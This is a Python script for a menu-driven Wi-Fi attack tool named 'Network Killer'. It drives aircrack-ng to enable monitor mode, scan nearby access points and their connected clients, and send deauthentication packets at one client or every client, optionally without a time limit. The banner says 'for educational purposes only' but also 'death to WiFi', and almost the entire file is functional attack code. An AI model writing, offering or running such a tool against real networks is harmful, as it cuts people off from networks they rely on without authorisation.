#!/usr/bin/env python3
"""
NETWORK KILLER - Professional WiFi Penetration Tool
Educational Version - For Cybersecurity Students
"""

import os
import sys
import time
import subprocess
from dataclasses import dataclass
from typing import List, Dict, Optional
import threading
from enum import Enum

class WiFiEncryption(Enum):
    WEP = "WEP"
    WPA = "WPA"
    WPA2 = "WPA2"
    WPA3 = "WPA3"
    OPEN = "OPEN"

@dataclass
class WirelessNetwork:
    number: int
    bssid: str
    ssid: str
    channel: str
    encryption: WiFiEncryption
    power: int
    speed: str
    clients: List['WirelessClient']

@dataclass
class WirelessClient:
    mac: str
    power: int
    packets: int

class NetworkKiller:
    def __init__(self):
        self.available_interfaces: List[str] = []
        self.interface: str = ""
        self.monitor_interface: str = ""
        self.networks: List[WirelessNetwork] = []
        self.is_monitor_mode = False
        self.scan_process = None
        self.current_target: Optional[WirelessNetwork] = None
        self.deauth_threads: List[threading.Thread] = []
        self.stop_deauth = False
        
    def display_banner(self):
        banner = """
\033[1;91m
    ███╗   ██╗███████╗████████╗██╗    ██╗ ██████╗ ██████╗ ██╗  ██╗      ██╗  ██╗██╗██╗     ██╗     ███████╗██████╗ 
    ████╗  ██║██╔════╝╚══██╔══╝██║    ██║██╔═══██╗██╔══██╗██║ ██╔╝      ██║ ██╔╝██║██║     ██║     ██╔════╝██╔══██╗
    ██╔██╗ ██║█████╗     ██║   ██║ █╗ ██║██║   ██║██████╔╝█████╔╝       █████╔╝ ██║██║     ██║     █████╗  ██████╔╝
    ██║╚██╗██║██╔══╝     ██║   ██║███╗██║██║   ██║██╔══██╗██╔═██╗       ██╔═██╗ ██║██║     ██║     ██╔══╝  ██╔══██╗
    ██║ ╚████║███████╗   ██║   ╚███╔███╔╝╚██████╔╝██║  ██║██║  ██╗      ██║  ██╗██║███████╗███████╗███████╗██║  ██║
    ╚═╝  ╚═══╝╚══════╝   ╚═╝    ╚══╝╚══╝  ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝      ╚═╝  ╚═╝╚═╝╚══════╝╚══════╝╚══════╝╚═╝  ╚═╝   
    ═══════════════════════════════════════════════════════════════════════════════════════════════════════════════
    ═══════════════════════════════════════════════════════════════════════════════════════════════════════════════
    
   ╔═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╗
   ║               Professional WiFi Penetration Tool                            NETWORK  KILLER                   ║
   ║                 FOR EDUCATIONAL PURPOSES ONLY                               DEATH  TO  WIFI                   ║
   ╚═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝                                                                   
\033[0m
        """
        print(banner)

    def display_main_menu(self):
        print("\n\033[1;96m" + "   ╔═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╗")
        print("   ║                                               📋 MAIN MENU                                                    ║")
        print("   ╠═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╣")
        print("   ║ 1. 📡 Select Network Interface                                                                                ║")
        print("   ║ 2. 🔧 Enable Monitor Mode                                                                                     ║") 
        print("   ║ 3. 🔍 Scan for Networks                                                                                       ║")
        print("   ║ 4. 🎯 Target Specific Network                                                                                 ║")
        print("   ║ 5. 🛑 Disable Monitor Mode                                                                                    ║")
        print("   ║ 6. 💀 Exit Network Killer                                                                                     ║")
        print("   \033[1;96m╚═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝\033[0m")

    def discover_wireless_interfaces(self) -> List[str]:
        interfaces = []
        try:
            result = subprocess.run(['iwconfig'], capture_output=True, text=True)
            for line in result.stdout.split('\n'):
                if 'IEEE 802.11' in line and 'no wireless extensions' not in line:
                    interface_name = line.split()[0]
                    interfaces.append(interface_name)
            
            if not interfaces:
                result = subprocess.run(['ip', 'link'], capture_output=True, text=True)
                for line in result.stdout.split('\n'):
                    if 'wl' in line and 'state' in line:
                        interface_name = line.split(':')[1].strip()
                        interfaces.append(interface_name)
            
            return interfaces
            
        except Exception as e:
            print(f"\n\033[1;91m❌ Error discovering interfaces: {e}\033[0m")
            return ['wlan0', 'wlan1']

    def select_network_interface(self) -> bool:
        self.display_banner()
        
        self.available_interfaces = self.discover_wireless_interfaces()
        
        if not self.available_interfaces:
            print("\n\033[1;91m❌ No wireless interfaces detected!\033[0m")
            time.sleep(2)
            return False
        
        print("  \n\033[1;94m📡 Available Network Interfaces:\033[0m")
        print("   ╔═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╗")
        print("   ║                                               NETWORK INTERFACES                                              ║")
        print("   ╠═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╣")
        for i, interface in enumerate(self.available_interfaces, 1):
            print(f"   ║  {i}. {interface:<105} ║")
        print("   ╚═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝")
        
        try:
            choice = int(input(f"\n\033[1;93m🎯 Select interface [1-{len(self.available_interfaces)}]: \033[0m"))
            
            if 1 <= choice <= len(self.available_interfaces):
                self.interface = self.available_interfaces[choice - 1]
                self.monitor_interface = f"{self.interface}mon"
                print(f"\n\033[1;92m✅ Selected interface: {self.interface}\033[0m")
                time.sleep(1)
                return True
            else:
                print("\n\033[1;91m❌ Invalid selection!\033[0m")
                time.sleep(1)
                return False
                
        except ValueError:
            print("\n\033[1;91m❌ Please enter a valid number!\033[0m")
            time.sleep(1)
            return False

    def get_custom_duration(self, operation_type: str) -> int:
        default_durations = {'scan_networks': 15, 'scan_clients': 10, 'deauth': 10}
        
        print(f"\n\033[1;94m⏰ Setting duration for {operation_type}\033[0m")
        print(f"\033[1;97mDefault: {default_durations[operation_type]} seconds\033[0m")
        
        try:
            duration = input("\033[1;93mEnter duration in seconds (Enter for default): \033[0m").strip()
            return int(duration) if duration and int(duration) > 0 else default_durations[operation_type]
        except ValueError:
            return default_durations[operation_type]

    def get_deauth_duration(self) -> Dict[str, int]:
        self.display_banner()
        
        print("  \n\033[1;94m⏰ Deauthentication Attack Duration\033[0m")
        print("  ╔═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╗")
        print("  ║                                            ATTACK DURATION SETTINGS                                           ║")
        print("  ╠═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╣")
        print("  ║  1. ⏱️  Specific duration (seconds)                                                                           ║")
        print("  ║  2. 🔄 Packet count                                                                                           ║")
        print("  ║  3. ♾️  Continuous (until stopped)                                                                            ║")
        print("  ╚═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝")
        
        try:
            choice = input("\033[1;93mSelect duration type [1-3]: \033[0m").strip()
            
            if choice == "1":
                seconds = input("\033[1;93mEnter duration in seconds: \033[0m").strip()
                return {'type': 'duration', 'value': int(seconds)}
            elif choice == "2":
                count = input("\033[1;93mEnter packet count: \033[0m").strip()
                return {'type': 'count', 'value': int(count)}
            else:
                return {'type': 'continuous', 'value': 0}
                
        except ValueError:
            return {'type': 'continuous', 'value': 0}

    def check_dependencies(self) -> bool:
        required_tools = ['airmon-ng', 'airodump-ng', 'aireplay-ng', 'aircrack-ng']
        missing_tools = []
        
        for tool in required_tools:
            try:
                result = subprocess.run(['which', tool], capture_output=True, text=True)
                if result.returncode != 0:
                    missing_tools.append(tool)
            except Exception:
                missing_tools.append(tool)
        
        if missing_tools:
            print(f"\033[1;91m❌ Missing tools: {', '.join(missing_tools)}\033[0m")
            print("\033[1;97mInstall with: sudo apt install aircrack-ng\033[0m")
            return False
        
        print("\033[1;92m✅ All required tools are installed\033[0m")
        return True

    def setup_monitor_mode(self) -> bool:
        if not self.interface:
            print("\n\033[1;91m❌ Please select network interface first!\033[0m")
            time.sleep(2)
            return False
            
        try:
            print(f"\n\033[1;94m📡 Enabling monitor mode on {self.interface}...\033[0m")
            
            subprocess.run(['sudo', 'airmon-ng', 'check', 'kill'], capture_output=True)
            result = subprocess.run(['sudo', 'airmon-ng', 'start', self.interface], capture_output=True, text=True)
            
            if "monitor mode enabled" in result.stdout.lower() or result.returncode == 0:
                self.is_monitor_mode = True
                iwconfig_result = subprocess.run(['iwconfig'], capture_output=True, text=True)
                for line in iwconfig_result.stdout.split('\n'):
                    if 'Mode:Monitor' in line and self.interface in line:
                        self.monitor_interface = line.split()[0]
                        break
                
                print(f"\n\033[1;92m✅ Monitor mode enabled on {self.monitor_interface}\033[0m")
                time.sleep(1)
                return True
            else:
                print("\n\033[1;91m❌ Failed to enable monitor mode!\033[0m")
                time.sleep(1)
                return False
                
        except Exception as e:
            print(f"\n\033[1;91m❌ Error: {e}\033[0m")
            time.sleep(1)
            return False

    def stop_monitor_mode(self) -> bool:
        try:
            print("\n\033[1;91m🛑 Disabling monitor mode...\033[0m")
            
            self.stop_deauth = True
            for thread in self.deauth_threads:
                if thread.is_alive():
                    thread.join(timeout=1)
            
            subprocess.run(['sudo', 'pkill', 'airmon-ng'], capture_output=True)
            subprocess.run(['sudo', 'pkill', 'airodump-ng'], capture_output=True)
            
            subprocess.run(['sudo', 'airmon-ng', 'stop', self.monitor_interface], capture_output=True)
            time.sleep(2)
            subprocess.run(['sudo', 'systemctl', 'start', 'NetworkManager'], capture_output=True)
            
            self.is_monitor_mode = False
            self.stop_deauth = False
            print("\n\033[1;92m✅ Monitor mode disabled\033[0m")
            time.sleep(1)
            return True
            
        except Exception as e:
            print(f"\n\033[1;91m❌ Error: {e}\033[0m")
            time.sleep(1)
            return False

    def scan_networks(self) -> List[WirelessNetwork]:
        if not self.is_monitor_mode:
            print("\n\033[1;91m❌ Monitor mode required!\033[0m")
            time.sleep(2)
            return []
        
        duration = self.get_custom_duration('scan_networks')
        
        print(f"\n\033[1;94m🔍 Scanning for networks ({duration}s)...\033[0m")
        
        try:
            scan_file = f"/tmp/scan_{int(time.time())}"
            cmd = ['sudo', 'airodump-ng', '--write', scan_file, '--output-format', 'csv', self.monitor_interface]
            
            self.scan_process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
            for i in range(duration):
                if self.stop_deauth:
                    break
                progress = (i + 1) / duration * 100
                bar = '█' * int(progress / 5) + '░' * (20 - int(progress / 5))
                print(f'\r    \033[1;96m[{bar}] {progress:.1f}%\033[0m', end='', flush=True)
                time.sleep(1)
            
            print()
            
            if self.scan_process:
                self.scan_process.terminate()
                self.scan_process.wait()
                time.sleep(2)
            
            csv_filename = scan_file + '-01.csv'
            self.networks = self.parse_airodump_output(csv_filename)
            self.cleanup_temp_files(scan_file)
            
            print(f"\n\033[1;92m✅ Found {len(self.networks)} networks\033[0m")
            return self.networks
            
        except Exception as e:
            print(f"\n\033[1;91m❌ Scan error: {e}\033[0m")
            return []

    def parse_airodump_output(self, csv_file: str) -> List[WirelessNetwork]:
        networks = []
        try:
            if not os.path.exists(csv_file):
                return []
            
            with open(csv_file, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read()
            
            if not content.strip():
                return []
            
            sections = content.split('\n\n')
            if len(sections) < 1:
                return []
            
            network_lines = [line for line in sections[0].split('\n') if line.strip() and 'BSSID' not in line]
            
            for i, line in enumerate(network_lines):
                if not line.strip():
                    continue
                    
                parts = [part.strip() for part in line.split(',') if part.strip()]
                if len(parts) < 6:
                    continue
                
                try:
                    bssid = parts[0]
                    power = -70
                    channel = "1"
                    
                    for part in parts:
                        if part.replace('-', '').isdigit() and len(part) <= 3:
                            try:
                                power_val = int(part)
                                if -100 <= power_val <= -20:
                                    power = power_val
                                    break
                            except ValueError:
                                continue
                        if part.isdigit() and 1 <= int(part) <= 14:
                            channel = part
                    
                    ssid = parts[-1] if parts[-1] else f"Hidden_Network_{i}"
                    
                    encryption_str = ' '.join(parts[4:7]).upper()
                    if 'WPA2' in encryption_str:
                        encryption = WiFiEncryption.WPA2
                    elif 'WPA' in encryption_str:
                        encryption = WiFiEncryption.WPA
                    elif 'WEP' in encryption_str:
                        encryption = WiFiEncryption.WEP
                    else:
                        encryption = WiFiEncryption.OPEN
                    
                    network = WirelessNetwork(
                        number=i + 1, bssid=bssid, ssid=ssid, channel=channel,
                        encryption=encryption, power=power, speed="54", clients=[]
                    )
                    networks.append(network)
                    
                except (ValueError, IndexError):
                    continue
            
            networks.sort(key=lambda x: x.power, reverse=True)
            for i, network in enumerate(networks):
                network.number = i + 1
                
        except Exception:
            networks = []
        
        return networks

    def display_networks_table(self):
        if not self.networks:
            print("\n\033[1;91m❌ No networks to display!\033[0m")
            return
        
        print("   ╔═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╗")
        print("   ║                                         📶 NETWORKS DISCOVERED                                                ║")
        print("   ╠═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╣")
        print("   ║ NUM  BSSID              SSID                    CH  ENCRYPTION  POWER  CLIENTS                                ║")
        print("   ╠═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╣")
        
        for network in self.networks:
            clients_count = len(network.clients)
            power_icon = "🔴" if network.power < 50 else "🟡" if network.power < 70 else "🟢"
            
            print(f"   ║ {network.number:<3}  {network.bssid:<17} {network.ssid[:20]:<22} {network.channel:<2}  {network.encryption.value:<10} {power_icon} {network.power:>3}dB  👥{clients_count:>2} {' ' * 30}    ║")
        
        print("   ╚═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝")

    def select_target_network(self) -> Optional[WirelessNetwork]:
        if not self.networks:
            print("\n\033[1;91m❌ No networks available!\033[0m")
            time.sleep(1)
            return None
        
        try:
            choice = int(input(f"\n\033[1;93m🎯 Select target network [1-{len(self.networks)}]: \033[0m"))
            
            if 1 <= choice <= len(self.networks):
                self.current_target = self.networks[choice - 1]
                print(f"\n\033[1;92m✅ Target: {self.current_target.ssid}\033[0m")
                return self.current_target
            else:
                print("\n\033[1;91m❌ Invalid selection!\033[0m")
                return None
                
        except ValueError:
            print("\n\033[1;91m❌ Please enter a number!\033[0m")
            return None

    def scan_network_clients(self, target: WirelessNetwork) -> List[WirelessClient]:
        if not self.is_monitor_mode:
            print("\n\033[1;91m❌ Monitor mode required!\033[0m")
            return []
        
        duration = self.get_custom_duration('scan_clients')
        print(f"\n\033[1;94m🔎 Scanning clients on {target.ssid} ({duration}s)...\033[0m")
        
        clients = []
        client_scan_file = f"/tmp/client_scan_{int(time.time())}"
        
        try:
            cmd = [
                'sudo', 'airodump-ng', '--bssid', target.bssid, '--channel', target.channel,
                '--write', client_scan_file, '--output-format', 'csv', self.monitor_interface
            ]
            
            scan_process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
            for i in range(duration):
                if self.stop_deauth:
                    break
                progress = (i + 1) / duration * 100
                bar = '█' * int(progress / 5) + '░' * (20 - int(progress / 5))
                print(f'\r    \033[1;96m[{bar}] {progress:.1f}%\033[0m', end='', flush=True)
                time.sleep(1)
            
            print()
            scan_process.terminate()
            scan_process.wait()
            time.sleep(2)
            
            clients = self.parse_client_scan(client_scan_file + '-01.csv', target.bssid)
            self.cleanup_temp_files(client_scan_file)
            
            print(f"\n\033[1;92m✅ Found {len(clients)} clients\033[0m")
            target.clients = clients
            return clients
            
        except Exception as e:
            print(f"\n\033[1;91m❌ Client scan error: {e}\033[0m")
            return []

    def parse_client_scan(self, csv_file: str, target_bssid: str) -> List[WirelessClient]:
        clients = []
        try:
            if not os.path.exists(csv_file):
                return []
            
            with open(csv_file, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read()
            
            if not content.strip():
                return []
            
            sections = content.split('\n\n')
            if len(sections) < 2:
                return []
            
            client_lines = sections[1].split('\n')[1:]
            
            for line in client_lines:
                if not line.strip():
                    continue
                
                parts = [part.strip() for part in line.split(',') if part.strip()]
                if len(parts) < 6:
                    continue
                
                try:
                    client_mac = parts[0].strip()
                    if not client_mac or len(client_mac) != 17:
                        continue
                    
                    power = -50
                    for part in parts:
                        if part.replace('-', '').isdigit() and len(part) <= 3:
                            try:
                                power_val = int(part)
                                if -100 <= power_val <= -10:
                                    power = power_val
                                    break
                            except ValueError:
                                continue
                    
                    packets = 0
                    for part in parts[1:4]:
                        if part.isdigit():
                            packets = int(part)
                            break
                    
                    clients.append(WirelessClient(mac=client_mac, power=power, packets=packets))
                    
                except (ValueError, IndexError):
                    continue
            
        except Exception:
            pass
        
        return clients

    def display_clients_table(self, target: WirelessNetwork):
        if not target.clients:
            print("\n\033[1;91m❌ No connected clients!\033[0m")
            return
        
        print("   ╔════════════════════════════════════════════════════════════════════════════════════════════════════════════════╗")
        print("   ║                                   👥 CLIENTS ON: {target.ssid:<20}                                             ║")
        print("   ╠════════════════════════════════════════════════════════════════════════════════════════════════════════════════╣")
        print("   ║ NUM  MAC ADDRESS        POWER  PACKETS  STATUS                                                                 ║")
        print("   ╠════════════════════════════════════════════════════════════════════════════════════════════════════════════════╣")
        
        for i, client in enumerate(target.clients, 1):
            status = "🟢 ACTIVE" if client.power > 50 else "🟡 WEAK" if client.power > 30 else "🔴 POOR   "
            print(f"   ║ {i:<3}  {client.mac:<17} 📶{client.power:>3}dB  {client.packets:>6}  {status:<10} {' ' * 40}                   ║")
        
        print("   ╚═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝")

    def continuous_deauth_attack(self, ap_mac: str, client_mac: str, duration_config: Dict):
        try:
            if duration_config['type'] == 'duration':
                end_time = time.time() + duration_config['value']
                while time.time() < end_time and not self.stop_deauth:
                    self.send_deauth_packet(ap_mac, client_mac)
                    time.sleep(0.5)
            elif duration_config['type'] == 'count':
                for i in range(duration_config['value']):
                    if self.stop_deauth:
                        break
                    self.send_deauth_packet(ap_mac, client_mac)
                    time.sleep(0.5)
            else:
                while not self.stop_deauth:
                    self.send_deauth_packet(ap_mac, client_mac)
                    time.sleep(0.5)
        except Exception:
            pass

    def send_deauth_packet(self, ap_mac: str, client_mac: str):
        try:
            cmd = ['sudo', 'aireplay-ng', '--deauth', '1', '-a', ap_mac, '-c', client_mac, self.monitor_interface]
            subprocess.run(cmd, capture_output=True, timeout=10)
        except Exception:
            pass

    def deauth_attack_menu(self, target: WirelessNetwork):
        while True:
            print("   ╔═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╗")
            print("   ║                                    🎯 ATTACK MENU: {target.ssid:<20}                                          ║")
            print("   ╠═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╣")
            print("   ║  1. 🎯 Target Specific Client                                                                                 ║")
            print("   ║  2. 🌐 Target All Clients                                                                                     ║") 
            print("   ║  3. 🔄 Rescan Clients                                                                                         ║")
            print("   ║  4. ⏹️  Stop All Attacks                                                                                       ║")
            print("   ║  5. ↩ Back to Main Menu                                                                                       ║")
            print("   ╚═══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝")
            
            try:
                choice = input("\n\033[1;93mSelect option [1-5]: \033[0m").strip()
                
                if choice == "1":
                    self.target_specific_client(target)
                elif choice == "2":
                    self.target_all_clients(target)
                elif choice == "3":
                    self.scan_network_clients(target)
                    self.display_clients_table(target)
                elif choice == "4":
                    self.stop_deauth = True
                    print("\n\033[1;92m⏹️  All attacks stopped\033[0m")
                    time.sleep(1)
                elif choice == "5":
                    break
                else:
                    print("\n\033[1;91m❌ Invalid option!\033[0m")
                    time.sleep(1)
                    
            except KeyboardInterrupt:
                break

    def target_specific_client(self, target: WirelessNetwork):
        if not target.clients:
            print("\n\033[1;91m❌ No clients to target!\033[0m")
            time.sleep(1)
            return
        
        self.display_clients_table(target)
        
        try:
            client_num = int(input(f"\n\033[1;93m🎯 Select client [1-{len(target.clients)}]: \033[0m"))
            
            if 1 <= client_num <= len(target.clients):
                client = target.clients[client_num - 1]
                duration_config = self.get_deauth_duration()
                self.execute_deauth_attack(target.bssid, client.mac, duration_config)
            else:
                print("\n\033[1;91m❌ Invalid selection!\033[0m")
                time.sleep(1)
                
        except ValueError:
            print("\n\033[1;91m❌ Please enter a number!\033[0m")
            time.sleep(1)

    def target_all_clients(self, target: WirelessNetwork):
        if not target.clients:
            print("\n\033[1;91m❌ No clients to target!\033[0m")
            time.sleep(1)
            return
        
        print(f"\n\033[1;91m⚠️  Targeting {len(target.clients)} clients!\033[0m")
        duration_config = self.get_deauth_duration()
        confirm = input("\n\033[1;93mConfirm? (y/n): \033[0m").lower()
        
        if confirm == 'y':
            for client in target.clients:
                self.execute_deauth_attack(target.bssid, client.mac, duration_config)

    def execute_deauth_attack(self, ap_mac: str, client_mac: str, duration_config: Dict):
        if not self.is_monitor_mode:
            print("\n\033[1;91m❌ Monitor mode required!\033[0m")
            return
        
        print(f"\n\033[1;91m⚡ Starting Deauth attack: {client_mac}\033[0m")
        
        attack_thread = threading.Thread(target=self.continuous_deauth_attack, args=(ap_mac, client_mac, duration_config))
        attack_thread.daemon = True
        attack_thread.start()
        
        self.deauth_threads.append(attack_thread)
        print(f"\033[1;92m✅ Attack started on {client_mac}\033[0m")

    def cleanup_temp_files(self, base_name: str):
        try:
            for ext in ['.csv', '.cap', '.netxml', '.kismet.csv']:
                for i in range(1, 10):
                    temp_file = f"{base_name}-{i:02d}{ext}"
                    if os.path.exists(temp_file):
                        os.remove(temp_file)
        except Exception:
            pass

    def main_menu(self):
        while True:
            self.display_banner()
            self.display_main_menu()
            
            try:
                choice = input("\n\033[1;93mSelect option [1-6]: \033[0m").strip()
                
                if choice == "1":
                    self.select_network_interface()
                elif choice == "2":
                    if self.interface:
                        self.setup_monitor_mode()
                    else:
                        print("\n\033[1;91m❌ Select interface first!\033[0m")
                        time.sleep(1)
                elif choice == "3":
                    if self.is_monitor_mode:
                        self.scan_networks()
                        self.display_networks_table()
                    else:
                        print("\n\033[1;91m❌ Enable monitor mode first!\033[0m")
                        time.sleep(1)
                elif choice == "4":
                    if self.networks:
                        target = self.select_target_network()
                        if target:
                            self.scan_network_clients(target)
                            self.display_clients_table(target)
                            self.deauth_attack_menu(target)
                    else:
                        print("\n\033[1;91m❌ Scan for networks first!\033[0m")
                        time.sleep(1)
                elif choice == "5":
                    self.stop_monitor_mode()
                elif choice == "6":
                    if self.is_monitor_mode:
                        self.stop_monitor_mode()
                    print("\n\033[1;92m" + "═" * 65 + "\033[0m")
                    print("\033[1;95m{:^65}\033[0m".format("🦴 Thanks for using NETWORK KILLER! 🦴"))
                    print("\033[1;92m" + "═" * 65 + "\033[0m")
                    break
                else:
                    print("\n\033[1;91m❌ Invalid option!\033[0m")
                    time.sleep(1)
                    
            except KeyboardInterrupt:
                print("\n\n\033[1;91m⏹️  Network Killer terminated!\033[0m")
                if self.is_monitor_mode:
                    self.stop_monitor_mode()
                break

def main():
    if os.geteuid() != 0:
        print("\033[1;91m❌ Run as root: sudo python3 network_killer.py\033[0m")
        sys.exit(1)
    
    tool = NetworkKiller()
    
    if not tool.check_dependencies():
        sys.exit(1)
    
    try:
        tool.main_menu()
    except Exception as e:
        print(f"\n\033[1;91m❌ Fatal error: {e}\033[0m")
        if tool.is_monitor_mode:
            tool.stop_monitor_mode()

if __name__ == "__main__":
    main()